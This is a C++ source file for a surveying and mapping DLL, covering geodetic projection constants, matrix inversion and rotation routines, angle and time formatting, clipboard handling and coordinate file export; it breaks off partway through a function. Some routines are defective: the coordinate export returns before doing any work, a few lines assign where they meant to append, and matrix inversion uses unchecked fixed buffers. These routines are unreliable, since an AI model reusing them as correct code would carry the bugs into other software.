// TPMS.cpp : Defines the initialization routines for the DLL.
//

#include "stdafx.h"
#include <afxdllx.h>
#include <ole2.h> // OLE2 Definitions
#include "Resource.h"
#include "..\comResource.h"
#include "..\TpSymbols.h"
#include "UserEllipsoid.h"
#include "tpms.h"
#include "Calculator.h"
#include "font.h"
#include "rowcursor.h"
#include "picture.h"
#include "PrintingColumns.h"
#include "HFString.h"
#include "MoveTableItems.h"
#include "Password.h"
#include "Geometry.h"
#include "DocAccess.h"
#include "DataLog.h"
#include <cmath>
#include "CSVFile.h"
#include "PaperSize.h"
#include <iostream>
#include <stdlib.h>
#include <stdio.h>
#include "dl_dxf.h"

class CDccument;
class CMSFlexGrid;

#ifdef _DEBUG
#define new DEBUG_NEW
#undef THIS_FILE
static char THIS_FILE[] = __FILE__;
#endif

#define MAX_BUFLEN 1000
#pragma warning(disable : 4244) /* Ignore warnings for types macro redefinition */
#pragma warning(disable : 4305) /* Ignore warnings for types macro redefinition */

#define WM_USER_GETREPORT (WM_USER + 67)

int CPrintingColumns::RowsToPrint = 40;
int CPrintingColumns::StartRow = 0;
int CPrintingColumns::RowsPerPage = 40;
int CPrintingColumns::Left = 10;
int CPrintingColumns::Top = 4;
int CPrintingColumns::Gap = 4;
ANGULARTYPES CDms::m_angularType = ang_dms;
CString COutputSpecs::DSTFormat = _T("%12.4fm");// distance format
CString COutputSpecs::XYZFormat = _T("%12.4fm");//xyz format
CString COutputSpecs::ANGFormat = _T("%03d° %02d\' %05.2f\"");//angular format
CString COutputSpecs::GEOFormat = _T("%03d° %02d\' %010.7f\"");//lonlat format
CString COutputSpecs::m_distanceFormat = _T("%12.4f");// distance
CString COutputSpecs::m_coordinateFormat = _T("%12.4f");//northing
CString COutputSpecs::m_dmsFormat = _T("%03d° %02d\' %05.2f\"");// angular, dms
CString COutputSpecs::m_hmsFormat = _T("%02dh %02d\' %06.3f\"");// time, hms
CString COutputSpecs::m_gradFormat = _T("%20.8fg");// angular, grad
CString COutputSpecs::m_radianFormat = _T("%20.fr");// angular, radian
CString COutputSpecs::m_ddFormat = _T("%08.5f°");// angular,dd
CString COutputSpecs::m_hmFormat = _T("%02dh %03d\'");// time,hm
CString COutputSpecs::m_hFormat = _T("%10dh");// time,h
CString COutputSpecs::m_dFormat = _T("%10d°");// angular,d
CString COutputSpecs::m_dmFormat = _T("%10d° %03d\'");// angular,dm
CString COutputSpecs::m_msFormat = _T("20d\' %03f\"");// angular,ms
CString COutputSpecs::m_mFormat = _T("%20d\"");// angular,m
CString COutputSpecs::m_sFormat = _T("%20.3f\"");// angular,s


CString CRegData::Ellipsoid = _T("Claeke 1880 Modified");
BOOL CRegData::ProjectionAssigned = true;
double CRegData::MeanRadius = 0.00;
double CRegData::MinorAxis = 0.00;
double CRegData::MajorAxis = 0.0;
double CRegData::Flattening = 0.0;
double CRegData::MeridianRadius = 0.0;
double CRegData::PrimeVerticalRadius = 0.0;
//general grid variables
CString CRegData::GridName = _T("NTM West Belt");
double CRegData::ScaleFactor = 0.9996;
double CRegData::FalseEasting = 500000.00;
double CRegData::FalseNorthing = 0.0;
double CRegData::CentralMeridian = 3.0 * DEGREE_TO_RADIAN;

	// projections
CString CRegData::LtmName = _T("NTM West Belt");
CString CRegData::UtmName = _T("UTM Zone31");
int CRegData::UtmZone = 31;
double CRegData::UtmCentralMeridian = 3.0 * DEGREE_TO_RADIAN;
double CRegData::UtmFalseNorthing = 0.0;
double CRegData::UtmFalseEasting = 500000.00;
double CRegData::UtmScaleFactor = 0.9996;
double CRegData::LtmCentralMeridian = 4.50 * DEGREE_TO_RADIAN;
double CRegData::LtmFalseNorthing = 0.0;
double CRegData::LtmFalseEasting = 230738.2070;
double CRegData::LtmScaleFactor = 0.99975;
//AutoCAD Settings
CString CCreateDXF::m_DistanceUnit = _T("Metre");
CString CCreateDXF::m_RefPlanNo = _T("");
CString CCreateDXF::m_Designation = _T("");
CString CCreateDXF::m_PlanNo = _T("");
CString CCreateDXF::m_SurName = _T("");
CString CCreateDXF::m_TitleOfSurvey = _T("");
CString CCreateDXF::m_Locality = _T("");
CString CCreateDXF::m_LGA = _T("");
CString CCreateDXF::m_Spr = _T("");
CString CCreateDXF::m_DateOfSurvey = _T("");
CString CCreateDXF::m_ScaleText = _T("");
int CCreateDXF::m_Scale = 500;
float CCreateDXF::m_dbTextSize = 2.0;
float CCreateDXF::m_beaconIdTextSize = 1.2;
float CCreateDXF::m_coordTextSize = 1.5;
float CCreateDXF::m_PlanNoTextSize = 1.5;
float CCreateDXF::m_SurNameTextSize = 1.5;
float CCreateDXF::m_DateTextSize = 1.5;
float CCreateDXF::m_TitleTextSize = 2.0;
float CCreateDXF::m_TitleBuddyTextSize = 1.5;
float CCreateDXF::m_PointStyle = 0.8;
float CCreateDXF::m_OrientTextSize = 1.2;
float CCreateDXF::m_ScaleTextSize = 1.0;
float CCreateDXF::m_BlockPlotTextSize = 1.0;
float CCreateDXF::m_OrPlanItemsTextSize = 1.2;
float CCreateDXF::m_AreaListingTextSize = 1.2;
float CCreateDXF::m_AreaTextSize = 1.2;
float CCreateDXF::m_BorderGap = 20;
float CCreateDXF::m_GridIntervalX = 50.0;
float CCreateDXF::m_GridIntervalY = 50.0;
bool CCreateDXF::m_ShowArea = true;
bool CCreateDXF::m_UpdateRegistry = false;


/////// shared data segment
#pragma data_seg("TDATA")
// ellipsoidal parameters
/*
extern "C"
{
	CString Ellipsoid;
	BOOL ProjectionAssigned = FALSE;
	double MeanRadius = 0.0;
	double MinorAxis = 0.0;
	double MajorAxis = 0.0;
	double Flattening = 0.0;
	double MeridianRadius = 0.0;
	double PrimeVerticalRadius = 0.0;
//general grid variables
	CString GridName;
	double ScaleFactor = 0.9996;
	double FalseEasting = 500000.0;
	double FalseNorthing = 0.0;
	double CentralMeridian = 3.0 * DEGREE_TO_RADIAN;
	// projections
	CString LtmName;
	CString UtmName;
	int UtmZone;
	double UtmCentralMeridian = 3.0 * DEGREE_TO_RADIAN;
	double UtmFalseNorthing = 0.0;
	double UtmFalseEasting = 500000.0;
	double UtmScaleFactor = 0.9996;
	double LtmCentralMeridian = 4.5 * DEGREE_TO_RADIAN;
	double LtmFalseNorthing = 0.0;
	double LtmFalseEasting = 0.0;
	double LtmScaleFactor = 0.0;

	BOOL m_Plotting = false;
	BOOL m_Updating = false;
//CPoint3d grid(0.0,0.0, 0.0);
	CString TableData = _T("\t");// to update data tables
}
*/
static AFX_EXTENSION_MODULE TPMSDLL = { NULL, NULL };


extern "C" int APIENTRY
DllMain(HINSTANCE hInstance, DWORD dwReason, LPVOID lpReserved)
{
	// Remove this if you use lpReserved
	UNREFERENCED_PARAMETER(lpReserved);

	if (dwReason == DLL_PROCESS_ATTACH)
	{
		TRACE0("TPMS.DLL Initializing!\n");
		
		// Extension DLL one-time initialization
		if (!AfxInitExtensionModule(TPMSDLL, hInstance))
			return 0;

	}
	else if (dwReason == DLL_PROCESS_DETACH)
	{
		TRACE0("TPMS.DLL Terminating!\n");
		// Terminate the library before destructors are called
		AfxTermExtensionModule(TPMSDLL);
	}
	return 1;   // ok
}

// Exported DLL initialization is run in context of running application
extern "C" void WINAPI InitTpms()
{
		// Insert this DLL into the resource chain
		new CDynLinkLibrary(TPMSDLL);

}

extern "C" void WINAPI MATINV(CArray<double, double>& A)
{//  inverse if matrix A[N,N]

      int N = A.GetSize() - 1;
	  double D, C[100],B[100];
      int k, i, j, L, M=N-1;
      A[0] = 1.0 / A[0];
	  if(!M) // IF(M)2900,2906,2900
		  return;
	 for(i = 0; i < M; i++)// 2900 DO 2905 I=1,M
	 {
      L=i+1;
      for(j = 0; j < i; j++)//DO 2901 J=1,I
		{
		B[j]=0.0;
		C[j]=0.0; //2901 C[J]=0.0;
		}
     for(j = 0; j < i; j++)//DO 2902 J=1,I
		  for(k = 0; k < i; k++)// DO 2902 K=1,I
		  {
			B[j]-=A[M*k+j] * A[M*L+k];// B(J)=B(J)-A(K,J)*A(L,K)
			C[k]-=A[M*k+j] * A[M*j+L]; //2902 C(K)=C(K)-A(K,J)*A(J,L)
		  }
     D = A[M*L+L]; //D=A(L,L)
     for(j = 0; j < i; j++)//DO 2903 J=1,I
			D+=C[j]* A[M*L+j];// 2903 D=D+C(J)*A(L,J)
     D = 1.0 / D;
     for(j = 0; j < i; j++)//DO 2904 J=1,I
		{
			A[M*j+L]=C[j]*D;// A(J,L)=C(J)*D
			A[+M*L+j]=B[j]*D;// A(L,J)=B(J)*D
			for(k = 0; k < i; k++)// DO 2904 K=1,I
				A[+M*j+k]+=B[k]*C[j]*D;// 2904 A(J,K)=A(J,K)+B(K)*C(J)*D
		}
	 A[M*L+L] = D; //2905 A(L,L)=D
	 }
	 return;
}


extern "C" void WINAPI pMATRANS(double* A, double* B,int I,int J)
{
      for(int l = 0; l < I; l++)//DO 1 L=1,I
		for(int m = 0; m < J; m++)//DO 1 M=1,J
			*(B+m*J+l) = *(A+m+I*l);
}

extern "C" void WINAPI pMATM(double* A, double* B, double* C,int I,int J, int K)
{
      for(int l = 0; l < K; l++)//DO 1 L=1,K
		for(int m = 0; m < I; m++)//DO 1 M=1,I
		{
			*(C+m+K*l)=0.0;
			for(int n = 0; n < J; n++)//DO 1 N=1,J
				*(C+m+K*l)+=*(A+m+J*n)**(B+n+K*l);
		}

}

extern "C" void WINAPI pMATM3(double* A,double* B,double* C,double* D,int M)
{
      int i, j, n;
	  double E[100];
	  for(i = 0; i < M; i++)//DO 1 I=1,M
		for(j = 0; j < M; j++)//DO 1 J=1,M
		{
			*(E+j+M*i)=0.0;
			for(n = 0; n < M; n++)// DO 1 N=1,M
				*(E+j+M*i)+=*(A+j+M*n)**(B+n+M*i);
		}

		for(i = 0; i < M; i++)//DO 2 I=1,M
			for(j = 0; j < M; j++)//DO 2 J=1,M
			{
				*(D+i*M +j)=0.0;
				for(n = 0; n < M; n++)//DO 2 N=1,M
					*(D+i*M +j)+=*(E+i+M*n)**(C+n+M*j);
			}

}

extern "C" void WINAPI MR1(double x, double* a)
{
// rotation matrix R1 for astronomic transformation
//      A[0][0]=1.0;
      *(a+0)=1.0;
//      A[0][1]=A[0][2]=A[1][0]=A[2][0]=0.0;
      *(a+1)=*(a+2)=*(a+3*1+0)=*(a+3*2+0)=0.0;
//      A[1][1]=A[2][2]=cos(x);
      *(a+3*1+1)=*(a+3*2+2)=cos(x);
//      A[1][2]=sin(x);
      *(a+3*1+2)=sin(x);
//      A[2][1]=-sin(x);
      *(a+3*2+1)=-sin(x);
}

extern "C" void WINAPI MR2(double x, double* a)
{
// rotation matrix R2 for astronomic transformation
//      A[0][0]=A[2][2]=cos(x);
      *(a+0)=*(a+3*2+2)=cos(x);
//      A[0][1]=A[1][0]=A[1][2]=A[2][1]=0.0;
      *(a+1)=*(a+3*1+0)=*(a+3*1+2)=*(a+3*2+1)=0.0;
//      A[0][2]=-sin(x);
      *(a+2)=-sin(x);
//      A[1][1]=1.0;
      *(a+3*1+1)=1.0;
//      A[2][0]= sin(x);
      *(a+3*2+0)= sin(x);
}

extern "C" void WINAPI MR3(double x, double* a)
{
// rotation matrix R3 for astronomic transformation
 //     A[0][0)=A[1][1]=cos(x);
      *(a+0)=*(a+3*1+1)=cos(x);
//    *[0][1]=sin(x);
      *(a+1)=sin(x);
//      A[0][2]=A[1][2]=A[2][0]=A[2][1]=0.0;
      *(a+2)=*(a+3*1+2)=*(a+3*2+0)=*(a+3*2+1)=0.0;
 //     A[1][0]=-sin(x);
      *(a+3*1+0)=-sin(x);
//      A[2][2]=1.0;
      *(a+3*2+2)=1.0;
}
extern "C" double WINAPI TimeToHours( CString str, int& day )
{
	CString h, m;// time to hours (double)
	int i;
	i = str.FindOneOf(_T("Dd"));
	if(i != -1)
	{
		str.SetAt(i, ' ');
		day = s2i(str.Left(i));
		str = str.Right(str.GetLength() - i);
		str.TrimLeft();
	}

	i = str.FindOneOf(_T("Hh"));
	if(i != -1)
	{
		str.SetAt(i, ' ');
		str.TrimLeft();
		h = str.Left(i);
		str = str.Right(str.GetLength() - i);
	}

	i = str.FindOneOf(_T("Mm"));
	if(i != -1)
	{
		str.SetAt(i, ' ');
		str.TrimLeft();
		m = str.Left(i);
		str = str.Right(str.GetLength() - i);
	}

	i = str.FindOneOf(_T("Ss"));
	if(i != -1)
	{
		str.SetAt(i, ' ');
		str.TrimLeft();
	}

	return (s2d(h) + s2d(m) / 60.0 + s2d(str) / 3600.0);

}

extern "C" void WINAPI Q60ToHms(double time, CString& string, BOOL Angular)
{
	// converts time in hours to hour min seconds
	// can be used to convert angle in degrees to deg min sec

    if(time ==0.0)
	{
	    string = _T("00 00 00.00");
		return;
	}
	  
	double  second, hr,mi, m, r = time;// duplicate
	int hour, degree, minute;
									
    r = fabs(r);// change to +ve
	m = modf(r,&hr);// take whole number
    m = modf(60.0 * m,&mi);// change integer part of minute
    second = 60.0 * m;// rest as second
	degree = hour = int(hr);
	minute = int(mi);
      if( (minute == 60) && (second == 0.0))
	  {
	  degree++;
      hour++;
      minute = 0;
	  }
      

    if(minute >= 59.0)
	{ 
		if(second >= 59.0)
		{
		second = 0.0;
        minute = 0;
        hour++;
		}
	}
	else if(minute < 59.0)
	{
      if(second > 59.0)
	  {
      second = 0.0;
      minute++;
	  }
	} 
	
      if(time < 0.0)
		  hour = -hour;

	if(Angular)// output angular units ie dms

	{
		if(hour == 0.0 && time < 0.0) 
			string.Format(_T("-%03.3dd %02.2d\' %8.5f\""),hour,minute,second);
			else
			string.Format(_T("%03.3dd %02.2d\' %8.5f\""),hour,minute,second);
	}
	else
	{
		if(hour == 0.0 && time < 0.0) 
			string.Format(_T("-%02.2dh %02.2dm %06.3fs"),hour,minute,second);
			else
			string.Format(_T("%02.2dh %02.2dm %06.3fs"),hour,minute,second);
	}




}

extern "C" HGLOBAL WINAPI GetClipData(CString str)
{	
	// get data for clipboard from the topo.. tabular data
	// ie. row ending with "\n" and columns separated with a tab
	
	// first find out how much space
	str.Replace(_T("\n"),_T("\r\n"));
	long cbTotal = str.GetLength();
	cbTotal +=1; // for end "\0"

	// allocate a shared global memory block for the data
	HGLOBAL hData = ::GlobalAlloc(GMEM_DDESHARE, cbTotal*sizeof(TCHAR));
	if (hData == NULL)
		return NULL;	// NULL for memory failure

	// now copy the strings
	LPTSTR lpOut = (LPTSTR)::GlobalLock(hData);
	ASSERT(lpOut != NULL);

	memcpy(lpOut, str, cbTotal*sizeof(TCHAR));
	lpOut += lstrlen(lpOut)*sizeof(TCHAR);
	*lpOut = '\0';
	ASSERT(lpOut + 1 == (LPCTSTR)::GlobalLock(hData) + cbTotal);

	return hData;
}

extern "C" HGLOBAL WINAPI PasteFromClipBoard(CString& str)
{	
	// get data from clipboard for the topo.. tabular data
	HANDLE hClipText;
	char* pClipText;
	char* pTempBuffer;
	
//	if (!OpenClipboard())
//	{
//		AfxMessageBox(IDS_CLIPBOARD_OPENFAIL);
//		return;
//	}

	hClipText = GetClipboardData(CF_TEXT);
	if(hClipText == NULL)
	{
		::CloseClipboard();
		AfxMessageBox(IDS_CLIPBOARD_TEXTFAIL);
		return 0;
	}
	
	pTempBuffer = new char[::GlobalSize(hClipText)];
	if(pTempBuffer == 0)
	{
		::CloseClipboard();
		AfxMessageBox(IDS_CLIPBOARD_MEMORYFAIL);
		return 0;
	}
	
	pClipText = (char*)::GlobalLock(hClipText);
	if(pClipText == NULL)
	{
		::CloseClipboard();
		delete[] pTempBuffer;
		AfxMessageBox(IDS_CLIPBOARD_TEXTFAIL);
		return 0;
	}
	memcpy( pTempBuffer, pClipText, ::GlobalSize(hClipText));

	::GlobalUnlock(hClipText);

	if(!::CloseClipboard())
		AfxMessageBox(IDS_CLIPBOARD_CLOSEFAIL);

	str.Insert(0, CA2T(pTempBuffer));
	delete[] pTempBuffer;
	return 0;

}

// This is based on BitmapToDIB() from DIBUTIL.C of the Microsoft WINCAP sample.
extern "C" bool BitmapToClipboard(HBITMAP hBM, HWND hWnd)
{
	if (!::OpenClipboard(hWnd))
		return false;
	::EmptyClipboard();

	BITMAP bm;
	::GetObject(hBM, sizeof(bm), &bm);

	BITMAPINFOHEADER bi;
	::ZeroMemory(&bi, sizeof(BITMAPINFOHEADER));
	bi.biSize = sizeof(BITMAPINFOHEADER);
	bi.biWidth = bm.bmWidth;
	bi.biHeight = bm.bmHeight;
	bi.biPlanes = 1;
	bi.biBitCount = bm.bmBitsPixel;
	bi.biCompression = BI_RGB;
	if (bi.biBitCount <= 1)	// make sure bits per pixel is valid
		bi.biBitCount = 1;
	else if (bi.biBitCount <= 4)
		bi.biBitCount = 4;
	else if (bi.biBitCount <= 8)
		bi.biBitCount = 8;
	else // if greater than 8-bit, force to 24-bit
		bi.biBitCount = 24;

	// Get size of color table.
	SIZE_T dwColTableLen = (bi.biBitCount <= 8) ? (1 << bi.biBitCount) * sizeof(RGBQUAD) : 0;

	// Create a device context with palette
	HDC hDC = ::GetDC(NULL);
	HPALETTE hPal = static_cast<HPALETTE>(::GetStockObject(DEFAULT_PALETTE));
	HPALETTE hOldPal = ::SelectPalette(hDC, hPal, FALSE);
	::RealizePalette(hDC);

	// Use GetDIBits to calculate the image size.
	::GetDIBits(hDC, hBM, 0, static_cast<UINT>(bi.biHeight), NULL,
		reinterpret_cast<LPBITMAPINFO>(&bi), DIB_RGB_COLORS);
	// If the driver did not fill in the biSizeImage field, then compute it.
	// Each scan line of the image is aligned on a DWORD (32bit) boundary.
	if (0 == bi.biSizeImage)
		bi.biSizeImage = ((((bi.biWidth * bi.biBitCount) + 31) & ~31) / 8) * bi.biHeight;

	// Allocate memory
	HGLOBAL hDib = ::GlobalAlloc(GMEM_MOVEABLE, sizeof(BITMAPINFOHEADER) + dwColTableLen + bi.biSizeImage);
	if (hDib)
	{
		union tagHdr_u
		{
			LPVOID             p;
			LPBYTE             pByte;
			LPBITMAPINFOHEADER pHdr;
			LPBITMAPINFO       pInfo;
		} Hdr;

		Hdr.p = ::GlobalLock(hDib);
		// Copy the header
		::CopyMemory(Hdr.p, &bi, sizeof(BITMAPINFOHEADER));
		// Convert/copy the image bits and create the color table
		int nConv = ::GetDIBits(hDC, hBM, 0, static_cast<UINT>(bi.biHeight),
			Hdr.pByte + sizeof(BITMAPINFOHEADER) + dwColTableLen,
			Hdr.pInfo, DIB_RGB_COLORS);
		::GlobalUnlock(hDib);
		if (!nConv)
		{
			::GlobalFree(hDib);
			hDib = NULL;
		}
	}
	if (hDib)
		::SetClipboardData(CF_DIB, hDib);
	::CloseClipboard();
	::SelectPalette(hDC, hOldPal, FALSE);
	::ReleaseDC(NULL, hDC);
	return NULL != hDib;
}
extern "C" CStdioFile* WINAPI GetBlockFileName(UINT nOpenFlags )
{	

	// get file dialog to open the data file
	DWORD dwFlags = OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT | OFN_EXPLORER | OFN_CREATEPROMPT | OFN_NOCHANGEDIR;

	CFileDialog  myFileDlg(true, _T("pcl"), _T("TopoGraphicxGIS.pcl"),dwFlags,_T("Parcellation Files (*.pcl)|*.pcl|Text Files (*.txt)|*.txt|All Files (*.*)|*.*||"));
	myFileDlg.m_ofn.lpstrTitle = _T("Opening Pacellation File");

	myFileDlg.DoModal();
	CString myFile = myFileDlg.GetPathName();

	try
		{
		CStdioFile* pFile = new CStdioFile(myFile, nOpenFlags );
		return pFile;
		// beging to process the file data
		}
	catch(CFileException* e)
		{
		#ifdef _DEBUG
		afxDump << "File could not be opened" << e->m_cause << "\n";
		#endif
		return NULL;
		}
	
	return NULL;

}

extern "C" long WINAPI PickPoint(CStdioFile* pFile, CMSFlexGrid & table, CString& bString, long HeaderRow, long pRow)
{
	if(!pFile)
		return pRow;// no file open
	CString str, string = _T("");
	long pointCol, northingCol, eastingCol, heightCol, nCols, rw;

	str.Format(IDS_POINTID_HEADER);
	pointCol = GetHeaderCol(&table, str, HeaderRow);
	
	str.Format(IDS_NORTHING_HEADER);
	northingCol = GetHeaderCol(&table, str, HeaderRow);

	str.Format(IDS_EASTING_HEADER);
	eastingCol = GetHeaderCol(&table, str, HeaderRow);

	str.Format(IDS_HEIGHT_HEADER);
	heightCol = GetHeaderCol(&table, str, HeaderRow);

	nCols = table.GetCols();
	rw = table.GetRow();

	//pick id, x, y, z = 0.0
	if(rw == pRow)
		return pRow;
	bString+=_T("\n");
	if( pRow == -1)
		pFile->WriteString(bString);

	if(pointCol != -1)
		string += table.GetTextMatrix(rw, pointCol) + _T(" ");// pointId
	if(northingCol != -1)
		string += table.GetTextMatrix(rw, northingCol) + _T(" ");// northing
	if(eastingCol != -1)
		string += table.GetTextMatrix(rw, eastingCol) + _T(" ");// eating
	if(heightCol != -1)
		string += table.GetTextMatrix(rw, heightCol) + _T(" ");// height
	string += _T("\n");// end with a newline char
	pFile->WriteString(string);// write data to file
	return rw;
}

extern "C" long WINAPI TWriteFile(CMSFlexGrid & table, CWordArray& rows, int dFormat, bool ttype)
{
	int n = rows.GetSize();
	if(n == 0)
	{
		AfxMessageBox(_T("No data has been selected, select data and try again"));
		return 0;
	}
	if(n > table.GetRows())
	{
		AfxMessageBox(_T("Inconsistent data selection, repeat data selection and try again"));
		return 0;
	}
	// get file dialog to open the data file
	DWORD dwFlags = OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT | OFN_EXPLORER | OFN_CREATEPROMPT | OFN_NOCHANGEDIR;

	CFileDialog  myFileDlg(TRUE, _T("txt"), _T("xyzOutput.txt"),dwFlags,_T("Coodinate Files (*.txt)|*.txt|All Files (*.*)|*.*||"));
	myFileDlg.m_ofn.lpstrTitle = _T("Opening Coordinates File");

	myFileDlg.DoModal();
	CString myFile = myFileDlg.GetPathName();
	CStdioFile* pFile;
	try
		{
		pFile = new CStdioFile(myFile, CFile::modeCreate
       | CFile::modeWrite | CFile::typeText  );
		return 1;
		// beging to process the file data
		}
	catch (CFileException* e)
		{
		#ifdef _DEBUG
		afxDump << _T("File could not be opened") << e->m_cause << _T("\n");
		#endif
		return NULL;
		}
	
		return 0;


	CString str, string = _T("");
	CString xp = _T(""), yp = _T(""), zp = _T(""), pp = _T(""), de = _T(",");
	CDataLog dl;
	if(dl.DoModal() == IDOK)
	{
		xp = dl.xpref;
		yp = dl.ypref;
		zp = dl.zpref;
		pp = dl.ptpref;
		de = dl.del;
	}
	long pointCol = 13L, northingCol = 11L, eastingCol = 12L, heightCol = -1;
	long comCol = 14L, rw;
	long HeaderRow = 0;
	if(!ttype)
	{
	str.Format(IDS_POINTID_HEADER);
	pointCol = GetHeaderCol(&table, str, HeaderRow);
	str.Format(IDS_NORTHING_HEADER);
	northingCol = GetHeaderCol(&table, str, HeaderRow);
	str.Format(IDS_EASTING_HEADER);
	eastingCol = GetHeaderCol(&table, str, HeaderRow);
	str.Format(IDS_HEIGHT_HEADER);
	heightCol = GetHeaderCol(&table, str, HeaderRow);
	str.Format(IDS_COMMENT_HEADER);
	comCol = GetHeaderCol(&table, str, HeaderRow);
	}

	//pick id, x, y, z = 0.0

	switch (dFormat)
	{
	case 0:// ptid x y z
		{
			for(int i = 0; i < rows.GetSize(); i++)
			{
				rw = rows[i];
				if(pointCol != -1)
					string += pp + table.GetTextMatrix(rw, pointCol) + de;// pointId
				if(eastingCol != -1)
					string += xp + table.GetTextMatrix(rw, eastingCol) + de;// eating
				if(northingCol != -1)
					string += yp + table.GetTextMatrix(rw, northingCol) + de;// northing
				if(heightCol != -1)
					string += zp + table.GetTextMatrix(rw, heightCol);// height
				else
					string += zp + _T("0.0");
				string += _T("\n");// end with a newline char
				pFile->WriteString(string);
				string.Empty();
			}
		}
		break;
	case 1:// ptid y x z
		{
			for(int i = 0; i < rows.GetSize(); i++)
			{
				rw = rows[i];
				if(pointCol != -1)
					string += pp + table.GetTextMatrix(rw, pointCol) + de;// pointId
				if(northingCol != -1)
					string += yp + table.GetTextMatrix(rw, northingCol) + de;// northing
				if(eastingCol != -1)
					string += xp + table.GetTextMatrix(rw, eastingCol) + de;// eating
				if(heightCol != -1)
					string += zp + table.GetTextMatrix(rw, heightCol);// height
				else
					string += zp + _T("0.0");
				string += _T("\n");// end with a newline char
				pFile->WriteString(string);
				string.Empty();
			}
		}
		break;
	case 2:// ptid x y z c
		{
			for(int i = 0; i < rows.GetSize(); i++)
			{
				rw = rows[i];
				if(pointCol != -1)
					string += pp + table.GetTextMatrix(rw, pointCol) + de;// pointId
				if(eastingCol != -1)
					string += xp + table.GetTextMatrix(rw, eastingCol) + de;// eating
				if(northingCol != -1)
					string += yp = table.GetTextMatrix(rw, northingCol) + de;// northing
				if(heightCol != -1)
					string += zp + table.GetTextMatrix(rw, heightCol) + de;// height
				else
					string += zp + _T("0.0");
				if(comCol != -1)
					string += table.GetTextMatrix(rw, comCol);// comment
				string += _T("\n");// end with a newline char
				pFile->WriteString(string);
				string.Empty();
			}
		}
		break;
	case 3:// ptid y x z c
		{
			for(int i = 0; i < rows.GetSize(); i++)
			{
				rw = rows[i];
				if(pointCol != -1)
					string += pp + table.GetTextMatrix(rw, pointCol) + de;// pointId
				if(northingCol != -1)
					string += yp + table.GetTextMatrix(rw, northingCol) + de;// northing
				if(eastingCol != -1)
					string += xp + table.GetTextMatrix(rw, eastingCol) + de;// eating
				if(heightCol != -1)
					string += zp + table.GetTextMatrix(rw, heightCol) + de;// height
				else
					string += zp + _T("0.0");
				if(comCol != -1)
					string += table.GetTextMatrix(rw, comCol);// comment
				string += _T("\n");// end with a newline char
				pFile->WriteString(string);
				string.Empty();
			}
		}
		break;
	case 4://  x y z ptid
		{
			for(int i = 0; i < rows.GetSize(); i++)
			{
				rw = rows[i];
				if(eastingCol != -1)
					string += xp + table.GetTextMatrix(rw, eastingCol) + de;// eating
				if(northingCol != -1)
					string += yp + table.GetTextMatrix(rw, northingCol) + de;// northing
				if(heightCol != -1)
					string += zp + table.GetTextMatrix(rw, heightCol) + de;// height
				else
					string += zp + _T("0.0");
				if(pointCol != -1)
					string += pp + table.GetTextMatrix(rw, pointCol);// pointId
				string += _T("\n");// end with a newline char
				pFile->WriteString(string);
				string.Empty();
			}
		}
		break;
	case 5://  y x z ptid
		{
			for(int i = 0; i < rows.GetSize(); i++)
			{
				rw = rows[i];
				if(northingCol != -1)
					string += yp + table.GetTextMatrix(rw, northingCol) + de;// northing
				if(eastingCol != -1)
					string += xp + table.GetTextMatrix(rw, eastingCol) + de;// eating
				if(heightCol != -1)
					string += zp + table.GetTextMatrix(rw, heightCol) + de;// height
				else
					string += zp + _T("0.0");
				if(pointCol != -1)
					string += pp = table.GetTextMatrix(rw, pointCol);// pointId
				string += _T("\n");// end with a newline char
				pFile->WriteString(string);
				string.Empty();
			}
		}
		break;
	}
}

extern "C" long WINAPI AddPointToRegister(CStdioFile* pFile, CMSFlexGrid& table, long HeaderRow, long pRow)
{
	if(!pFile)
		return pRow;// no file open
	CString str, string = _T("");
	long pointCol, northingCol, eastingCol, heightCol, nCols, rw;

	str.Format(IDS_POINTID_HEADER);
	pointCol = GetHeaderCol(&table, str, HeaderRow);
	
	str.Format(IDS_NORTHING_HEADER);
	northingCol = GetHeaderCol(&table, str, HeaderRow);

	str.Format(IDS_EASTING_HEADER);
	eastingCol = GetHeaderCol(&table, str, HeaderRow);

	str.Format(IDS_HEIGHT_HEADER);
	heightCol = GetHeaderCol(&table, str, HeaderRow);
	nCols = table.GetCols();
	rw = table.GetRow();

	//pick id, x, y, z = 0.0
	if(rw == pRow)
		return pRow;
	
	if(pointCol != -1)
		string += table.GetTextMatrix(rw, pointCol) + _T(" ");// pointId
	if(northingCol != -1)
		string += table.GetTextMatrix(rw, northingCol) + _T(" ");// pointId
	if(eastingCol != -1)
		string += table.GetTextMatrix(rw, eastingCol) + _T(" ");// pointId
	if(heightCol != -1)
		string += table.GetTextMatrix(rw, heightCol) + _T(" ");// pointId
	string += _T("\n");// end with a newline char
	pFile->WriteString(string);// write data to file
	return rw;
}

extern "C" int WINAPI cInHd(CMSFlexGrid& table, long col)
{
// gets the maximum characters for column col
	long row = table.GetRows();
	int l = 0;
	CString str;
	for(long r = 0; r < row; r++)
	{
		str =  table.GetTextMatrix(r, col); str.Trim();
		l = __max(l, str.GetLength() + 1);
	}
	return l;

}
extern "C" void WINAPI FindAndReplace(CMSFlexGrid& table, CFindReplaceDialog* Frd, long& rowFind, BOOL bFindOnly)
{
	long col;
	CString str;
	BOOL b = rowFind > table.GetRows() - 1;
	rowFind = b ? 1 : rowFind + 1;
	if(bFindOnly)
	{
		col = table.GetCol();
//		rowFind = b ? 1 : rowFind + 1;
		if(Frd->FindNext())
			GetRowCol(table, Frd->GetFindString(), rowFind, col, Frd->MatchCase());
		table.SetRow(rowFind);
		table.SetCol(col);
		table.SetTopRow(rowFind);
		table.SetRowSel(rowFind);
	}
	else
	{ 
		if(Frd->FindNext())
		{
			col = table.GetCol();
		//	rowFind = rowFind <= 0 ? 1 : rowFind + 1;
	//		rowFind = b ? 1 : rowFind + 1;
			GetRowCol(table, Frd->GetFindString(), rowFind, col, Frd->MatchCase());
			table.SetRow(rowFind);
			table.SetCol(col);
			table.SetTopRow(rowFind);
			table.SetRowSel(rowFind);
		}
        else if(Frd->ReplaceCurrent())
		{
			str = table.GetText();
			str.Replace(Frd->GetFindString(), Frd->GetReplaceString());
			table.SetText(str);
	}
        else if(Frd->ReplaceAll())
		{
			for(long r = 1; r < table.GetRows(); r++)
				for(long c = 0; c < table.GetCols(); c++)
					{
						str = table.GetTextMatrix(r, c);
						str.Replace(Frd->GetFindString(), Frd->GetReplaceString());
						table.SetTextMatrix(r, c, str);
					}
		}
	}

}

extern "C" long WINAPI GetRowCol(CMSFlexGrid& table, CString& FindString, long& row, long& col, BOOL Case)
{
// gets the row and col for FindString
	long rows = table.GetRows(), cols = table.GetCols();
